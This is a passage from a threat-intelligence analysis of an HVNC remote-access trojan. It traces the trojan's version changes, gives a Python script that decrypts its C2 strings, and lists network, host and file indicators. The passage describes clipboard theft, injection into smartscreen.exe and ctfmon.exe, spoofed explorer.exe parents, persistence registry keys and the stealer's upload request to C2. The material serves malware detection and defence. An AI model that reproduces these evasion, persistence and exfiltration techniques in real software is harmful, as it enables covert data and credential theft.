| Network stack | fixed WebSocket key, no Accept check, proxy support | as version 1 | rewritten | as late version 2 |
| ZIP modules | written to disk and run | as version 1 | as version 1 | unpacked and run with `pythonw.exe` |

**Version 1 to version 2**

-   Browser commands move to a job queue on a worker thread. In version 1 every DevTools call and teardown blocks the control channel.
    
-   `fs:download` gains multi-file selections and error reasons. Version 1 zips a single folder but cannot download a selection.
    
-   `.heiz` injection gains the `smartscreen.exe` / `ctfmon.exe` host, the Bitdefender and HitmanPro.Alert checks and the thread-hijack path. Version 1 always injects into the first installed browser by APC.
    
-   VNC capture gains a `StretchBlt` capture path (10 win32u syscalls in version 1, 13 in version 2).
    
-   The browser launch adds `--disable-gpu` and `--remote-allow-origins=*`.
    

**Late version 2: clipboard theft and a new network stack**

-   **Clipboard theft.** `clipboard` reads the clipboard text (Unicode, up to 8 KB) and sends it. Once a session has started, the agent loop and the hidden-desktop loop also check the clipboard sequence number and send every new clipboard text without a command.
    
-   **Paste.** `paste` types Base64-supplied text of up to 4 KB into the target window. On the hidden desktop it posts a `WM_CHAR` message per character in chunks of 200; in VNC mode it clicks at the last cursor position and types with `SendInput`.
    
-   **Network rewrite.**
    
    -   The WebSocket key is now random per connection, and the `Sec-WebSocket-Accept` value (SHA-1 of the key and the WebSocket GUID) and the HTTP 101 status are checked.
    -   When DoH fails, names are resolved by plain DNS over UDP 53 to the DNS servers listed in the registry.
    -   Proxy support is gone.
    -   The TLS ClientHello is unchanged, so the JA3 still matches.

**Version 3: Python modules**

A `.zip` module is now kept in memory like a `.heiz` module. On `module:end`:

1.  The HVNC parses the ZIP itself (stored entries only, as there is no decompression code) and writes every entry to the module folder.
    
2.  It looks for an entry named `pythonw.exe` and for the first entry whose name ends in `.html`.
    
3.  If it finds both, it starts `"<dir>\pythonw.exe" "<dir>\<name>.html"`, either with `CreateProcessW` and a hidden window or with `ZwCreateUserProcess` under a spoofed `explorer.exe` parent.
    

This lets the operator push a bundled Python runtime with a script and run it without a console window. The `task` persistence method gains an `-Argument` parameter to match.

### Decoding the Strings

The HVNC's strings use ChaCha20 with a 48-byte block of custom constants and key, a 12-byte nonce and a separate block counter for every string. All three change from build to build. The C2 table is a list of `{pointer, length, counter}` descriptors in `.rdata`. The function below decrypts one string; we run it on the C2 table of build `070` ([92df17cb94b77374408e52e2f1ed3b994f04e42bb2b2d8f2b9d235e4b4ae537c](https://www.unpac.me/results/5e01096b-7a21-4077-838e-394681a92c4e?hash=92df17cb94b77374408e52e2f1ed3b994f04e42bb2b2d8f2b9d235e4b4ae537c#/)), whose 48-byte block is at RVA `0x9C3C0`.

```python
import struct
import pefile


def rotl(v, n):
    return ((v << n) | (v >> (32 - n))) & 0xffffffff


def quarter(s, a, b, c, d):
    s[a] = (s[a] + s[b]) & 0xffffffff; s[d] = rotl(s[d] ^ s[a], 16)
    s[c] = (s[c] + s[d]) & 0xffffffff; s[b] = rotl(s[b] ^ s[c], 12)
    s[a] = (s[a] + s[b]) & 0xffffffff; s[d] = rotl(s[d] ^ s[a], 8)
    s[c] = (s[c] + s[d]) & 0xffffffff; s[b] = rotl(s[b] ^ s[c], 7)


def chacha_block(consts_key, nonce, counter):
    # ChaCha20 with the sample's own 16-byte constants and 32-byte key (48 bytes total)
    state = list(struct.unpack('<12I', consts_key)) + [counter & 0xffffffff] + list(struct.unpack('<3I', nonce))
    w = state[:]
    for _ in range(10):
        quarter(w, 0, 4, 8, 12); quarter(w, 1, 5, 9, 13); quarter(w, 2, 6, 10, 14); quarter(w, 3, 7, 11, 15)
        quarter(w, 0, 5, 10, 15); quarter(w, 1, 6, 11, 12); quarter(w, 2, 7, 8, 13); quarter(w, 3, 4, 9, 14)
    return struct.pack('<16I', *[(x + y) & 0xffffffff for x, y in zip(w, state)])


def decrypt_string(consts_key, nonce, counter, data):
    # every string has its own counter; strings are shorter than 64 bytes or use consecutive blocks
    out = bytearray()
    for i in range(0, len(data), 64):
        ks = chacha_block(consts_key, nonce, counter + i // 64)
        out += bytes(a ^ b for a, b in zip(data[i:i + 64], ks))
    return bytes(out).split(b'\0')[0].decode('latin-1')


def read_rva(pe, rva, size):
    return pe.get_data(rva, size)
```

Decrypt the three C2 table entries of build `070`:

```python
SAMPLE = '92df17cb94b77374408e52e2f1ed3b994f04e42bb2b2d8f2b9d235e4b4ae537c'
CONSTS_KEY_RVA = 0x9C3C0                        # 48 bytes: 16-byte constants + 32-byte key
NONCE = bytes.fromhex('30d7086694d77c1fd6330f3d')
# C2 table descriptors: {pointer, length, counter}
C2_TABLE = [(0x99A98, 0x1B, 0x9613CEE1), (0x99AB8, 0x1C, 0x9613CEE2), (0x99AD8, 0x1C, 0x9613CEE3)]

pe = pefile.PE(SAMPLE)
consts_key = read_rva(pe, CONSTS_KEY_RVA, 48)
for ptr, length, counter in C2_TABLE:
    url = decrypt_string(consts_key, NONCE, counter, read_rva(pe, ptr, length))
    print(hex(counter), url.replace('.', '[.]'))
```

```bash
0x9613cee1 wss://hegweagfvwqga[.]com/ws
0x9613cee2 wss://fgsdgeasbhjasg[.]com/ws
0x9613cee3 wss://fgsdgeasbhjasg[.]com/ws
```

## IOCs

### Network

| Indicator | Notes |
| --- | --- |
| `hegweagfvwqga[.]com` | HVNC C2 (`wss://.../ws`), stealer exfiltration |
| `fgsdgeasbhjasg[.]com` | HVNC C2, stealer exfiltration |
| `haladgfwdgagasfa[.]com` | HVNC C2, stealer exfiltration |
| `lenaogfkalgklagl[.]com` | HVNC C2, stealer exfiltration |
| `meloafgagagbmsd[.]com` | HVNC C2 |
| `meynonewluslowtop[.]com` | HVNC C2 |
| `salobakodasofne[.]com` | HVNC C2 (version 1) |
| `ajdbsgjlgbdfgsdlfkbskldf[.]com` | HVNC C2 (version 1) |
| `ksgksgagsadgwesgoasdgbpkm[.]com` | HVNC C2 |
| `belmenloradingo[.]com` | HVNC C2 (version 3, generation 2 chain) |
| `belmenloradingonew[.]com` | HVNC C2 (version 3, generation 2 chain) |
| `c195af5d97d6ca29871bcc87062ad987` | JA3 of the HVNC's TLS client (single cipher suite `0x1301`), all versions |
| `POST https://<C2>:8443/api/v2/report/diagnostic?c=...&id=...&o=...&t=...` | Stealer upload, `application/octet-stream`, Chrome 144 User-Agent |
| DoH `POST /dns-query` to 8.8.8.8 or 1.1.1.1 by IP | From a non-browser process; includes a TXT query for `google.com` |
| `GET /json` to `127.0.0.1:9222` | DevTools control of the hidden browser, from a non-browser process |

All C2 domains were registered at Ultahost and sit behind Cloudflare.

### Host

| Artefact | Value |
| --- | --- |
| Hidden desktop | `D1`, `D2`,... |
| Profile clones | `%TEMP%\Profile_<profile name>` (never removed) |
| Dropped modules | `%TEMP%\modules\<name>` |
| Shell pipes | `\Device\NamedPipe\S.<8 hex>` (stdin), `\Device\NamedPipe\A.<8 hex>` (stdout and stderr) |
| Persistence | `HKCU\...\CurrentVersion\Run`, `HKCU\Environment\UserInitMprLogonScript`, `HKCU\...\Windows NT\CurrentVersion\Windows\Load`, `HKCU\Software\Classes\CLSID\{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1}\InprocServer32`, or an AtLogon scheduled task running a file in `%TEMP%\modules\` |
| Browser command line | `--remote-debugging-port=... --remote-allow-origins=* --disable-blink-features=AutomationControlled ... --user-data-dir=...\Profile_...` |
| Process tree | `smartscreen.exe`, `ctfmon.exe` or a browser started with `explorer.exe` as the spoofed parent and then written to |
| Stealer | Browsers started with `explorer.exe` as parent, then terminated; a DLL whose export directory names `chrome_decrypt.dll` with export `Bootstrap` |
| Injector version resource | "HardSoft Inc." / "Host Network Service" / `hostdiag.exe` |

### File Traits

-   **Crypter:** x64 MSVC GUI EXE of 1.6 to 3.8 MB, imports only the static C runtime's kernel32 set, has a `.fptable` section, a `.rdata` section filled with CSS and JavaScript text, and a version resource from a made-up vendor.
    
-   **Loader:** x64 DLL, EntryPoint 0, ImageBase `0x13FFF0000`, a `.pad` section, a second PE header in a section at RVA `0x10000`, and a parameter block starting with `0xDF8C3A24` in the last section.
    
-   **HVNC:** x64 EXE with a decoy-sized import table. The API hash seed `0xD4A1BF6B` appears as an immediate many times. The DoH dead-drop XOR key `19829c6f78aad7353d884d8f678b956c0a3f4bbce8b414203fc7679b1647368e` is in `.rdata` in every build.
